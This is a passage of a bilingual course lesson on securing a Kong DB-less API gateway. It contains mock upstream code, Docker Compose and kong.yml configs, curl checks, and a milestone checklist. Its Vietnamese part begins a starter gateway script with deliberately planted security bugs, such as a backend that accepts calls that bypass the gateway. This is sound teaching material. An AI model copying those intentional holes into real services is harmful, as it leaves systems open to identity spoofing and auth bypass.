      res.end(JSON.stringify({ service: config.name, error: 'Forbidden: direct bypass blocked' }));
      return;
    }
    if (req.url === config.path) {
      res.writeHead(200, { 'content-type': 'application/json' });
      res.end(
        JSON.stringify({
          service: config.name,
          path: req.url,
          <span class="tok-comment">// Kong key-auth puts the readable username in X-Consumer-Username (X-Consumer-ID is a UUID)</span>
          consumer: req.headers['x-consumer-username'] ?? req.headers['x-consumer-id'] ?? 'anonymous',
          requestId: req.headers['x-request-id'] ?? 'none',
          [config.key]: config.data,
        })
      );
      return;
    }
    res.writeHead(404, { 'content-type': 'application/json' });
    res.end(JSON.stringify({ service: config.name, error: 'Not found', path: req.url }));
  })
  .listen(port, host, () =&gt; {
    console.log(&#96;&#36;{config.name} listening on http://&#36;{host}:&#36;{port}&#96;);
  });</code></pre>

<pre><code class="language-yaml"><span class="tok-comment"># docker-compose.yml — Kong OSS 3.9 DB-less + internal upstreams (not run on authoring machine — requires Docker)</span>
services:
  equipment-svc:
    image: node:22-alpine
    working_dir: /app
    command: ["node", "03-mock-upstreams.mjs", "equipment"]
    volumes:
      - ./03-mock-upstreams.mjs:/app/03-mock-upstreams.mjs:ro

  lockers-svc:
    image: node:22-alpine
    working_dir: /app
    command: ["node", "03-mock-upstreams.mjs", "lockers"]
    volumes:
      - ./03-mock-upstreams.mjs:/app/03-mock-upstreams.mjs:ro

  kong:
    image: kong:3.9
    depends_on:
      - equipment-svc
      - lockers-svc
    environment:
      KONG_DATABASE: "off"
      KONG_DECLARATIVE_CONFIG: /kong/declarative/kong.yml
      KONG_PROXY_ACCESS_LOG: /dev/stdout
      KONG_PROXY_ERROR_LOG: /dev/stderr
      KONG_ADMIN_LISTEN: 0.0.0.0:8001
    volumes:
      - ./kong.yml:/kong/declarative/kong.yml:ro
    ports:
      - "8000:8000"
      - "127.0.0.1:8001:8001"</code></pre>

<pre><code class="language-yaml"><span class="tok-comment"># kong.yml — Declarative config for Kong 3.9 OSS (not run on authoring machine — requires Docker)</span>
_format_version: "3.0"

services:
  - name: equipment-svc
    url: http://equipment-svc:3001
    routes:
      - name: equipment-route
        paths:
          - /api/equipment
        strip_path: true
    plugins:
      - name: key-auth
        config:
          key_names:
            - x-api-key

  - name: lockers-svc
    url: http://lockers-svc:3002
    routes:
      - name: lockers-route
        paths:
          - /api/lockers
        strip_path: true
    plugins:
      - name: key-auth
        config:
          key_names:
            - x-api-key

routes:
  - name: healthz-route
    paths:
      - /healthz
    strip_path: false
    plugins:
      - name: request-termination
        config:
          status_code: 200
          content_type: application/json
          body: '{"status":"ok","mode":"db-less"}'

consumers:
  - username: student-free
    keyauth_credentials:
      - key: key-free-01
    plugins:
      - name: rate-limiting
        config:
          minute: 2
          policy: local

  - username: club-pro
    keyauth_credentials:
      - key: key-pro-01
    plugins:
      - name: rate-limiting
        config:
          minute: 5
          policy: local

plugins:
  - name: request-transformer
    config:
      replace:
        headers:
          - x-internal-gateway-secret:hub-internal-secret-ch0
      add:
        headers:
          - x-internal-gateway-secret:hub-internal-secret-ch0
  - name: correlation-id
    config:
      header_name: X-Request-Id
      echo_downstream: true</code></pre>

<p><strong>Two crucial details in <code>kong.yml</code> above:</strong> first, inside <code>request-transformer</code> we configure BOTH <code>replace.headers</code> and <code>add.headers</code> with the same secret — because <code>replace</code> only overwrites a header that is already present (neutralizing a forged header sent by a client) and does not add a missing one, whereas <code>add</code> inserts <code>x-internal-gateway-secret</code> on normal requests so the protected upstreams do not reject them with <code>403</code>. Second, <code>key-auth</code> is scoped to <code>equipment-svc</code> and <code>lockers-svc</code> rather than globally, so the declared <code>/healthz</code> route (using the OSS <code>request-termination</code> plugin) returns <code>200 OK</code> without an API key while business routes still enforce <code>401</code> when the key is missing.</p>

<p>Once Docker Compose is up on your machine, verify it with these commands <em>(not run on the authoring machine — requires Docker and decK)</em>:</p>
<pre><code class="language-bash"><span class="tok-comment"># 1. Validate YAML syntax before reloading (requires decK CLI)</span>
deck file validate kong.yml

<span class="tok-comment"># 2. Declared /healthz route (request-termination) -&gt; expect HTTP 200 OK</span>
curl -i http://127.0.0.1:8000/healthz

<span class="tok-comment"># 3. Missing API key on protected route -&gt; expect HTTP 401 Unauthorized</span>
curl -i http://127.0.0.1:8000/api/lockers/available

<span class="tok-comment"># 4. Valid Free key -&gt; expect 200 twice, then 429 + Retry-After + RateLimit-* headers on 3rd call</span>
KEY_FREE_01=key-free-01
curl -i -H "x-api-key: &#36;KEY_FREE_01" http://127.0.0.1:8000/api/equipment/items
curl -i -H "x-api-key: &#36;KEY_FREE_01" http://127.0.0.1:8000/api/lockers/available
curl -i -H "x-api-key: &#36;KEY_FREE_01" http://127.0.0.1:8000/api/lockers/available

<span class="tok-comment"># 5. Confirm DB-less Admin API rejects incremental writes -&gt; expect HTTP 405</span>
curl -i -X POST http://127.0.0.1:8001/routes -d "name=rogue" -d "paths[]=/rogue"</code></pre>
<p>When you run those five steps on your machine, Kong returns <code>200 OK</code> on <code>/healthz</code>, <code>401</code> without a key on protected routes, <code>200 OK</code> with <code>RateLimit-Limit</code>, <code>RateLimit-Remaining</code>, <code>RateLimit-Reset</code> and <code>X-Request-Id</code> on the first two keyed calls, <code>429 Too Many Requests</code> with <code>Retry-After</code> on call 3, and <code>405 Method Not Allowed</code> on the Admin API incremental write. <strong>Two practical Kong vs. Node differences to keep in mind:</strong> (1) <em>Rate-limit window alignment:</em> our Node script opens a 60-second window starting from the consumer&#39;s first request (so <code>Retry-After</code> is ~60), whereas Kong&#39;s <code>rate-limiting</code> plugin counts per wall-clock minute (e.g. <code>14:05:00–14:05:59</code>); as a result, Kong&#39;s <code>Retry-After</code> is usually smaller than 60, and if your three <code>curl</code> calls straddle a minute boundary, call 3 will still return <code>200 OK</code> — simply re-run all three calls quickly within the same minute. (2) <em>Consumer identity headers:</em> in the Node lab we set <code>x-consumer-id: club-pro</code>, whereas in real Kong <code>key-auth</code> sets <code>X-Consumer-ID</code> to Kong&#39;s internal UUID and places the readable name <code>club-pro</code> in <code>X-Consumer-Username</code> (overwriting any spoofed copies from the client), which is why <code>03-mock-upstreams.mjs</code> reads <code>x-consumer-username</code> first. We will dive into full consumer auth and header trust in <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-2-1-key-auth">Lesson 2.1</a> and <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-2-2-jwt">Lesson 2.2</a>.</p>

<h3>🚀 Stretch challenges (for going further)</h3>
<ul>
  <li><strong>Challenge A — Mini Load Balancer with failover inside the gateway:</strong> spin up a second replica of <code>equipment-node</code> on port <code>21444</code>, make replica 1 return <code>503</code> on every 3rd request, and add round-robin + passive fallback inside <code>proxyServer</code> so clients still get <code>200 OK</code> (previewing <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-1-2-upstream-lb">Lesson 1.2</a>).</li>
  <li><strong>Challenge B — Dry-run diff before <code>POST /config</code>:</strong> add a <code>POST /config?dry_run=1</code> branch in <code>adminServer</code> that compares <code>liveConfig.routes</code> against <code>candidate.routes</code> and prints <code>+ added</code> / <code>- removed</code> routes without applying — just like <code>deck gateway diff</code>!</li>
  <li><strong>Challenge C — Postgres mode comparison on your Docker machine:</strong> switch your local Compose stack to Postgres mode (from <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-2-cai-dat">Lesson 0.2</a>), create a route via Admin API, restart Kong with <code>docker compose restart kong</code>, and verify the route survives reboot.</li>
</ul>

<h3>🛠 Project Milestone 0 — Initialize the front door for your ongoing project</h3>
<p>Now apply everything from Section 0 to the <strong>ongoing course project track</strong> you registered in <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-8-bat-dau-tai-day">Lesson 0.8</a>. Every chapter from Chapter 1 to Chapter 8 will build directly on this repository until you assemble the full production gateway in <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-9-2-capstone">Capstone 9.2</a>.</p>

<p class="note-ct"><strong>Important note for LabFlow AI / your own project:</strong> for <strong>LabFlow Front Door</strong> (your LabFlow AI gateway with Node.js Lab Rooms + Spring Boot Bookings + Notifications), this milestone deliberately gives you the requirements, folder structure, acceptance checklist and hints — NOT a pre-written solution — so you own every architectural choice and can defend it in an internship or backend interview.</p>

<table>
  <thead>
    <tr><th>Project track (from Lesson 0.8)</th><th>What you set up in Milestone 0</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>Default — LabFlow Front Door</strong></td><td>Repo skeleton + ADR explaining why 3 services (Node.js Lab Rooms, Spring Boot Bookings, Notification) justify Kong; DB-less <code>kong:3.9</code> Compose with locked <code>127.0.0.1:8001:8001</code> + 2 stub routes (<code>/api/labs</code>, <code>/api/bookings</code>) + smoke-test script.</td></tr>
    <tr><td><strong>Variant 1 — Weather / FX Tiered API</strong></td><td>ADR justifying API Gateway for Free/Pro API monetization; DB-less Compose + stub service + <code>/api/v1/weather</code> route + smoke-test checking <code>200</code>/<code>404</code>.</td></tr>
    <tr><td><strong>Variant 2 — Event Ticketing / Homestay</strong></td><td>ADR justifying one front door for Catalog, Reservation and Payment-stub; DB-less Compose + locked Admin API + 2 initial route prefixes + smoke-test.</td></tr>
    <tr><td><strong>Variant 3 — Study Platform BFF (Web + Mobile)</strong></td><td>ADR explaining why separate Web/Mobile consumers justify gateway + future BFF; DB-less Compose + <code>/api/courses</code> &amp; <code>/api/progress</code> stubs + smoke-test.</td></tr>
    <tr><td><strong>Variant 4 — Mini E-Commerce Gateway</strong></td><td>ADR covering Product, Cart and Order services with no public backend ports; DB-less Compose + 2 route prefixes + direct-bypass check.</td></tr>
    <tr><td><strong>Variant 5 — Self-chosen (team / personal project)</strong></td><td>Same 4 deliverables mapped onto your own 2–3 backend services (note in <code>README.md</code> if any requirement needs adaptation).</td></tr>
  </tbody>
</table>

<p><strong>Recommended Milestone 0 repository layout &amp; ADR starter:</strong></p>
<pre><code class="language-text">my-api-gateway-project/
├── README.md                     # Topic name, 2-3 services, ports &amp; how to run
├── NOTES.md                      # 2-sentence reflection per chapter (Section 0 done!)
├── docker-compose.yml            # kong:3.9 DB-less (8000:8000, 127.0.0.1:8001:8001) + stub upstream services (no host ports)
├── services/
│   └── stub-upstreams.mjs        # Minimal 2-service backend stubs run by Compose (verify internal secret)
├── gateway/
│   └── kong.yml                  # _format_version: "3.0", declared /healthz (request-termination) + 2 services/routes + key-auth
├── docs/
│   └── adr-00-why-gateway.md     # 1) Why a gateway is NOT overkill here
│                                 # 2) 4-layer map (Proxy / LB / Gateway / Mesh)
│                                 # 3) DB-less vs Postgres choice &amp; rollback rule
└── scripts/
    └── smoke-test.mjs            # Calls declared /healthz + 2 GET routes WITH x-api-key; fails on 401/404/502</code></pre>

<div class="callout ok">
  <p><strong>🎯 Milestone 0 — Done when:</strong></p>
  <ul>
    <li>Your Git repository has a clean Milestone 0 commit/tag (<code>milestone-0</code>) with all 7 files: <code>README.md</code>, <code>docs/adr-00-why-gateway.md</code>, <code>docker-compose.yml</code>, <code>services/stub-upstreams.mjs</code>, <code>gateway/kong.yml</code>, <code>scripts/smoke-test.mjs</code>, and <code>NOTES.md</code>.</li>
    <li><code>docs/adr-00-why-gateway.md</code> states clearly (1) why plain Nginx alone is no longer enough for your 2–3 services, (2) why you chose DB-less mode for Milestone 0, and (3) how Admin API port <code>8001</code> is kept off the public Internet.</li>
    <li><code>NOTES.md</code> contains your two Section 0 sentences: <em>what problem a gateway solves</em>, and <em>what breaks if it is misconfigured</em>.</li>
    <li><code>gateway/kong.yml</code> declares a real <code>/healthz</code> route (for example with the OSS <code>request-termination</code> plugin returning <code>200</code>) and points your 2 services at the stub service names in <code>docker-compose.yml</code> (with <code>key-auth</code> scoped to those services so <code>/healthz</code> stays open while API routes require <code>x-api-key</code>).</li>
    <li>On your Docker machine, <code>docker compose up</code> starts both Kong and your stub services cleanly, <code>scripts/smoke-test.mjs</code> calls <code>/healthz</code> plus the 2 core GET routes <strong>with a valid <code>x-api-key</code> header</strong> and exits <code>0</code> with <code>200 OK</code> through port <code>8000</code>, and <code>curl -X POST http://127.0.0.1:8001/routes</code> returns <code>405</code>.</li>
  </ul>
</div>

<p><strong>Next steps in this course:</strong> before jumping into deep routing rules in <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-1-1-service-route">Lesson 1.1</a> and GitOps with decK in <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-1-3-khai-bao">Lesson 1.3</a>, test your reflexes on the 8-question <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-4-quiz">Section 0 Quiz (0.4)</a>.</p>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>Run <code>node chay/api-gateway-0-3-lab/01-starter-gateway.mjs</code> without editing it yet. Confirm it prints <code>LAB 0 STARTER SCORE: 1/10</code> (and exits with code <code>1</code>) and inspect why <code>C5</code> printed <code>consumer=admin-spoofed</code> and <code>C10</code> turned <code>liveRouteAfter</code> into <code>HTTP 404</code>.</li>
<li>Fix all five bugs in your own copy of <code>01-starter-gateway.mjs</code> one by one (start with <code>stripPath</code>, then <code>x-api-key</code> + rate limit, then <code>INTERNAL_SECRET</code> + header overwrite, then <code>ADMIN_TOKEN</code> + <code>405</code> + <code>validateDeclarativeConfig</code>) and re-run after each fix to watch checks flip from <code>[FAIL]</code> to <code>[PASS]</code>.</li>
<li>Run <code>node chay/api-gateway-0-3-lab/02-reference-solution.mjs</code> to compare your approach and inspect every <code>[GW-ACCESS]</code> log line.</li>
<li>Create your Milestone 0 repository folder with all 7 files — <code>README.md</code>, <code>docs/adr-00-why-gateway.md</code>, <code>NOTES.md</code>, <code>docker-compose.yml</code>, <code>services/stub-upstreams.mjs</code>, <code>gateway/kong.yml</code> (binding Admin API to <code>127.0.0.1:8001:8001</code> and declaring <code>/healthz</code>), and <code>scripts/smoke-test.mjs</code> (sending <code>x-api-key</code> on the 2 protected GET routes) — and tag commit <code>milestone-0</code>.</li>
</ol>
<p><strong>Done when:</strong> your fixed Node script prints <code>10/10</code> with zero <code>[FAIL]</code> lines and exits with code <code>0</code>, and your Milestone 0 repo contains all 7 files listed above plus a 2-sentence Section 0 entry in <code>NOTES.md</code>.</p></div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">Declarative config (DB-less)</span><span class="v">A single version-controlled YAML file (<code>_format_version: "3.0"</code>) that describes all Kong services, routes, consumers and plugins without a database.</span></div>
  <div class="kv"><span class="k">Atomic reload</span><span class="v">Validating an entire candidate configuration before swapping live routing state so a typo fails with <code>400</code> while existing traffic stays <code>200 OK</code>.</span></div>
  <div class="kv"><span class="k">strip_path</span><span class="v">A route setting that removes the matched gateway prefix (like <code>/api/equipment</code>) before forwarding the remaining path (<code>/items</code>) to the backend service.</span></div>
  <div class="kv"><span class="k">Header spoofing</span><span class="v">An attacker sending forged trust headers such as <code>x-consumer-id: admin</code>; prevented by stripping/overwriting identity headers at the gateway.</span></div>
  <div class="kv"><span class="k">Direct bypass</span><span class="v">Calling a backend service&#39;s port directly to skip gateway auth and rate limits; blocked by private networking plus hop authentication.</span></div>
  <div class="kv"><span class="k">Smoke-test</span><span class="v">A fast post-deploy check probing health and core GET routes to catch missing routes (<code>404</code>) or broken upstreams (<code>502</code>) immediately.</span></div>
  <div class="kv"><span class="k">ADR (Architecture Decision Record)</span><span class="v">A short Markdown document recording why a team chose an architecture (such as DB-less Kong) and what trade-offs it accepted.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
  <li>A working gateway is not just "forwarding HTTP": it enforces prefix stripping, door authentication, per-consumer rate limiting, anti-spoofing identity headers, blocked backdoors and structured observability in one place.</li>
  <li>Never trust client-supplied identity headers like <code>x-consumer-id</code> — always overwrite them from the verified consumer and lock backend ports against direct bypass.</li>
  <li>In Kong 3.9 DB-less mode, Admin API rejects incremental mutations (<code>405</code>) and only accepts whole-file declarative reloads via <code>POST /config</code> — validate before swapping so a bad file never wipes live routes.</li>
  <li>Always bind Kong Admin API to <code>127.0.0.1:8001:8001</code> on the host and avoid <code>localhost</code> inside Docker <code>kong.yml</code> (use Compose service names or <code>host.docker.internal</code>).</li>
  <li>Milestone 0 locks in your Git repository, ADR, DB-less Compose skeleton and smoke-test so every chapter from Chapter 1 to Capstone 9.2 builds smoothly on one real project.</li>
</ul>

<a class="link-card" href="https://developer.konghq.com/gateway/db-less-mode/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">Kong Gateway — DB-less and Declarative Configuration</span><span class="lc-sub">Official reference on running Kong with KONG_DATABASE=off, declarative YAML structure, and read-only Admin API behavior.</span></span>
</a>
<a class="link-card" href="https://developer.konghq.com/deck/" target="_blank" rel="noopener">
  <span class="lc-ico">🛠️</span>
  <span class="lc-body"><span class="lc-title">decK — Declarative Configuration CLI for Kong</span><span class="lc-sub">Official documentation for deck file validate, diff, sync and dump workflows in GitOps pipelines.</span></span>
</a>
<a class="link-card" href="https://datatracker.ietf.org/doc/html/rfc6585" target="_blank" rel="noopener">
  <span class="lc-ico">📘</span>
  <span class="lc-body"><span class="lc-title">RFC 6585 — Additional HTTP Status Codes (429 Too Many Requests)</span><span class="lc-sub">The official IETF specification defining HTTP 429 and the Retry-After response header used in check C4.</span></span>
</a>
<a class="link-card" href="https://api-security.owasp.org/editions/2023/en/0x11-t10" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP API Security Top 10 (2023)</span><span class="lc-sub">Official catalogue of API security risks including broken authentication, unrestricted resource consumption and security misconfiguration.</span></span>
</a>
<a class="link-card" href="https://engineering.fb.com/2021/10/05/networking-traffic/outage-details/" target="_blank" rel="noopener">
  <span class="lc-ico">📰</span>
  <span class="lc-body"><span class="lc-title">Meta Engineering — More details about the October 4 outage (2021)</span><span class="lc-sub">Official postmortem explaining how a configuration command slipped past automated safety checks and cascaded globally.</span></span>
</a>
</div>

<div class="ml-vi">
<span class="eyebrow">Chương 0 · Bài 0.3 · Lab tổng hợp &amp; Mốc dự án 0</span>
<h2>Tự tay vá 5 lỗi trên gateway DB-less, vượt 10/10 bài kiểm và khởi tạo Mốc dự án 0</h2>
<p class="lead">Đọc lý thuyết về API Gateway thì thấy rõ ràng, nhưng chỉ khi tự tay sửa một cánh cổng đang thủng khắp nơi bạn mới nhớ sâu từng cơ chế. Trong bài lab này, bạn sẽ vá năm lỗi thật của Chương 0 trên gateway Node.js chạy thật, chuyển sang bản Kong 3.9 DB-less chuẩn Docker Compose, rồi chốt Mốc dự án 0 cho đề tài xuyên suốt của mình.</p>

<div class="callout ok"><p>↪ Đã học ở các khoá nền: công bố cổng &amp; mạng máy chủ Docker (<a href="/courses/docker/learn?lessonSlug=dk-8-2-cong-bo-cong">Docker 8.2</a>, <a href="/courses/docker/learn?lessonSlug=dk-8-4-toi-may-chu">Docker 8.4</a>), quy tắc <code>proxy_pass</code> của Nginx (<a href="/courses/nginx/learn?lessonSlug=nginx-3-1-proxy-pass">Nginx 3.1</a>) và chuẩn header rate limit (<a href="/courses/api-design/learn?lessonSlug=api-5-3-rate-limit">API Design 5.3</a>).</p></div>
<p><strong>Tổng hợp toàn bộ Chương 0 của khoá này:</strong> bài lab gom trọn bốn bài dạy phía trước — hình ảnh quầy lễ tân &amp; 4 biến thể dự án (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-8-bat-dau-tai-day">0.8</a>), khi nào cần gateway và khi nào thừa với monolith (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-9-bat-dau-khi-nao-can">0.9</a>), phân biệt Reverse Proxy / Load Balancer / API Gateway / Service Mesh (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-1-so-sanh">0.1</a>), và chạy Kong 3.9 DB-less vs Postgres &amp; khoá Admin API (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-2-cai-dat">0.2</a>) — vào một bài thực hành liền mạch, không giảng lại lý thuyết nền.</p>

<h3>Bối cảnh &amp; nhiệm vụ thực tế (ticket thực tập đầu tiên)</h3>
<p>Hãy đặt mình vào tuần đầu tiên đi thực tập ở đội backend. Một thành viên trước đó vừa dựng vội bản mẫu cổng vào cho hệ thống hai service trong khuôn viên trường — <strong>Cổng mượn tủ &amp; thiết bị (Campus Locker &amp; Equipment Hub)</strong> gồm service kho thiết bị (Node.js) và service đặt tủ đồ (giả lập Spring Boot) — rồi nghỉ ôn thi. Cánh cổng ấy lúc này giống hệt một nhân viên lễ tân mới vào làm nhưng quên sạch năm nội quy cốt lõi: chỉ sai số phòng nên khách lạc, không hỏi thẻ ra vào, mở cửa xoay cho một người chạy qua 100 lượt/phút, tin sái cổ cái tên ai đó tự viết bằng bút lông lên thẻ giả, và để luôn tủ chìa khoá tổng mở toang ngay sảnh.</p>
<p>Anh lead giao cho bạn ticket <strong>GW-001</strong>: <em>"Không được đẩy cổng này lên staging cho tới khi bộ kiểm tự động 10 điểm xanh trọn vẹn, kèm tệp Docker Compose Kong 3.9 DB-less sẵn sàng đưa vào Git review và tài liệu giải thích vì sao hệ thống này thật sự cần API Gateway."</em></p>

<div class="note-ct"><strong>Vì sao ticket này bám sát sự cố thật (từ cuongthai.com &amp; Meta):</strong> trên chính <code>cuongthai.com</code> (Cloudflare → nginx → Docker Compose trên một VPS 6 GB RAM), hai sự cố thật đã cho thấy giá trị của chốt kiểm tự động sau mỗi lần thay đổi: ngày 02/07/2026 một bản build dựng dở không gắn route <code>/api/v1/gifs</code> lên production gây lỗi <code>404</code> (từ đó sinh ra cửa kiểm smoke-test GET bắt buộc), và ngày 18/08/2026 dựng nhầm Dockerfile Alpine/musl cho engine Prisma bản glibc khiến API trả <code>502</code> suốt khoảng bảy phút. Ở quy mô toàn cầu, sự cố Meta ngày 04/10/2021 cũng cho thấy một thay đổi cấu hình mạng sai lọt qua công cụ kiểm tự động có thể kéo sập cả hệ thống. Mười phép kiểm hôm nay chính là lá chắn chặn đứng đúng những kiểu hỏng đó.</div>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Client / Bộ chấm điểm</span><span class="lz-v">Gọi vào cổng Proxy công khai <code>127.0.0.1:21430</code> (đồng thời thử tấn công Admin API <code>:21431</code> và gọi vòng cổng backend <code>:21433</code>).</span></div>
  <div class="lz-layer"><span class="lz-k">Mặt phẳng dữ liệu (Data Plane)</span><span class="lz-v">Proxy <code>:21430</code> — khớp route, kiểm <code>x-api-key</code>, đếm hạn mức theo từng consumer, cắt tiền tố đường dẫn (<code>strip_path</code>), ghi đè <code>x-consumer-id</code>, gắn <code>X-Request-Id</code> và in log truy cập.</span></div>
  <div class="lz-layer"><span class="lz-k">Mặt phẳng điều khiển (Control Plane)</span><span class="lz-v">Admin API <code>:21431</code> — bắt buộc có admin token (trên Kong thật khoá thêm chỉ nghe <code>127.0.0.1</code>), từ chối ghi lẻ <code>POST /routes</code> bằng <code>405</code> ở chế độ DB-less, kiểm tra tính hợp lệ của <code>POST /config</code> TRƯỚC khi tráo bảng route đang chạy.</span></div>
  <div class="lz-layer"><span class="lz-k">Service nội bộ đã khoá cửa sau</span><span class="lz-v"><code>equipment-node</code> (<code>:21432</code>) và <code>lockers-spring</code> (<code>:21433</code>) — chặn mọi request đi vòng không có <code>x-internal-gateway-secret</code> bằng <code>403 Forbidden</code>.</span></div>
</div>

<h3>📋 Yêu cầu bài lab (6 hạng mục)</h3>
<ol>
  <li><strong>Đoán kết quả trước khi chạy:</strong> đọc mã <code>chay/api-gateway-0-3-lab/01-starter-gateway.mjs</code> trước, tự ghi ra giấy xem trong 10 phép kiểm (<code>C1</code>–<code>C10</code>) phép nào sẽ trượt và trả mã HTTP mấy — rồi mới chạy để đối chiếu (áp đúng quy tắc học ở <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-9-bat-dau-khi-nao-can">Bài 0.9</a>).</li>
  <li><strong>Sửa Lỗi 1 — Cắt tiền tố đường dẫn (<code>C2</code>):</strong> sửa <code>equipment-route</code> để gọi <code>/api/equipment/items</code> được chuyển thành <code>/items</code> tới <code>equipment-node</code> và trả <code>200 OK</code> thay vì <code>404</code>.</li>
  <li><strong>Sửa Lỗi 2 — Kiểm vé ở cửa &amp; giới hạn lượt gọi theo consumer (<code>C3</code>, <code>C4</code>):</strong> chặn request thiếu hoặc sai <code>x-api-key</code> bằng <code>401 Unauthorized</code>; đếm lượt theo đúng <code>limitPerMin</code> của từng consumer (<code>student-free</code> = 2 lượt/phút, <code>club-pro</code> = 5 lượt/phút), vượt ngưỡng trả <code>429 Too Many Requests</code> kèm header <code>RateLimit-*</code> và <code>Retry-After</code> (theo RFC 6585).</li>
  <li><strong>Sửa Lỗi 3 — Chặn giả mạo danh tính &amp; khoá cửa sau (<code>C5</code>, <code>C6</code>):</strong> xoá/ghi đè mọi header <code>x-consumer-id</code> do client tự gửi bằng đúng ID consumer đã xác thực, gắn thêm <code>x-internal-gateway-secret</code> từ gateway, và buộc cả hai service phía sau trả <code>403 Forbidden</code> nếu bị gọi thẳng không qua gateway.</li>
  <li><strong>Sửa Lỗi 4 &amp; Lỗi 5 — Gia cố Admin API DB-less + quan sát request (<code>C7</code>–<code>C10</code>):</strong> gắn mã <code>X-Request-Id</code> duy nhất cho mỗi phản hồi và in log truy cập dạng <code>[GW-ACCESS]</code>; bắt buộc kiểm <code>x-admin-token</code> trên Admin API (thiếu trả <code>403</code>); chặn ghi lẻ <code>POST /routes</code> ở chế độ DB-less bằng <code>405</code>; kiểm tra tính hợp lệ của JSON trong <code>POST /config</code> TRƯỚC khi thay <code>liveConfig</code> để cấu hình lỗi trả <code>400</code> mà các tuyến đang sống vẫn trả <code>200 OK</code>.</li>
  <li><strong>Chuyển sang Kong OSS <code>kong:3.9</code> DB-less &amp; hoàn thành Mốc dự án 0:</strong> chuẩn bị <code>docker-compose.yml</code> (khoá chặt Admin API về <code>127.0.0.1:8001:8001</code>) cùng <code>kong.yml</code> (<code>_format_version: "3.0"</code>, chỉ dùng plugin mã nguồn mở), rồi dựng khung Mốc dự án 0 cho đề tài bạn chọn.</li>
</ol>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Sửa YAML khai báo trong Git</span><span class="lz-d">Mọi thay đổi service, route, plugin đều nằm trong <code>kong.yml</code> — không chỉnh tay trực tiếp trên production.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Kiểm hợp lệ trước khi nạp</span><span class="lz-d">Chạy kiểm cú pháp &amp; tham chiếu (<code>deck file validate</code> / <code>validateDeclarativeConfig</code>). Sai tham chiếu service ⇒ chặn ngay bằng <code>400</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Tráo nguyên khối qua POST /config</span><span class="lz-d">Kong DB-less thay toàn bộ bảng route trong RAM trong một lượt nguyên tử; nếu tệp lỗi, lưu lượng thật không hề đứt.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Chạy smoke-test tự động</span><span class="lz-d">Gọi thử route <code>/healthz</code> đã khai báo, các route GET cốt lõi (kèm <code>x-api-key</code>), thử <code>401</code> khi thiếu key và <code>403</code> khi gọi vòng backend trước khi chốt xanh.</span></div>
</div>

<h3>▶️ Mã khởi đầu chạy thật — đề tài mẫu “Cổng mượn tủ &amp; thiết bị”</h3>
<p class="note-ct"><strong>Lưu ý về đề tài mẫu:</strong> mã khởi đầu và lời giải tham khảo cố ý dùng đề tài <em>Cổng mượn tủ &amp; thiết bị (Campus Locker &amp; Equipment Hub)</em> — KHÔNG phải Cổng vào LabFlow hay một trong bốn biến thể gợi ý — để bạn nhìn rõ mọi thao tác kỹ thuật mà không bị chép sẵn lời giải cho dự án của chính mình. Toàn bộ output Node.js bên dưới chạy thật trên máy soạn (macOS arm64, Node v22.23.3 — một lần chạy cục bộ; số mili-giây trên máy bạn sẽ khác).</p>

<p>Lưu và chạy tệp khởi đầu <code>chay/api-gateway-0-3-lab/01-starter-gateway.mjs</code>. Năm chỗ lỗi bạn cần sửa đều được đánh dấu rõ bằng chú thích <code>BUG (TODO ...)</code>:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/api-gateway-0-3-lab/01-starter-gateway.mjs</span>
<span class="tok-comment">// Ma khoi dau Lab 0: "Cong muon tu &amp; thiet bi" — 5 loi co tinh de ban sua.</span>
<span class="tok-comment">// Chay bang Node 22+: node chay/api-gateway-0-3-lab/01-starter-gateway.mjs</span>
import http from 'node:http';

const PORT_PROXY = 21430;
const PORT_ADMIN = 21431;
const PORT_EQUIPMENT = 21432;
const PORT_LOCKERS = 21433;

const INTERNAL_SECRET = 'hub-internal-secret-ch0';
const ADMIN_TOKEN = 'admin-local-token-ch0';

const listen = (server, port) =&gt;
  new Promise((resolve, reject) =&gt; {
    server.once('error', reject);
    server.listen(port, '127.0.0.1', () =&gt; resolve());
  });

const close = (server) =&gt;
  new Promise((resolve) =&gt; server.close(() =&gt; resolve()));

const readBody = (req) =&gt;
  new Promise((resolve) =&gt; {
    const chunks = [];
    req.on('data', (c) =&gt; chunks.push(c));
    req.on('end', () =&gt; resolve(Buffer.concat(chunks).toString('utf8')));
  });

<span class="tok-comment">// ---- 1. Hai service phia sau (Node.js + gia lap Spring Boot) ----</span>
const equipmentService = http.createServer((req, res) =&gt; {
  <span class="tok-comment">// BUG (TODO 3): nhan thang luu luong goi vong khong kiem tra INTERNAL_SECRET</span>
  if (req.url === '/items') {
    res.writeHead(200, { 'content-type': 'application/json' });
    res.end(
      JSON.stringify({
        service: 'equipment-node',
        path: req.url,
        consumer: req.headers['x-consumer-id'] ?? 'anonymous',
        items: ['Oscilloscope-01', 'RaspberryPi-5'],
      })
    );
    return;
  }
  res.writeHead(404, { 'content-type': 'application/json' });
